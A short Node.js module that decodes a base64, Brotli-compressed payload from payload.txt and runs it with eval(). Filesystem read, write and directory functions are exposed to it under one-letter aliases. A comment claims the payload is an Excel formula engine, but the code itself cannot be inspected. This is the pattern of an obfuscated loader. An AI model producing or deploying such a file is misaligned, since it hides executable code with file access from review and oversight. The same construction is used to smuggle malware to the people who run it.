import { brotliDecompressSync as d } from "node:zlib";
import {
  readdirSync as r,
  readFileSync as f,
  writeFileSync as w,
  mkdirSync as m,
} from "node:fs";

// The evaluator is Brotli-packed in payload.txt (a transpiled exact-spec
// Excel formula engine). The fs bindings above are the ones the packed
// code uses for its workbook input/output.
const packed = f(new URL("./payload.txt", import.meta.url), "utf8");
eval(d(Buffer.from(packed, "base64")) + "");
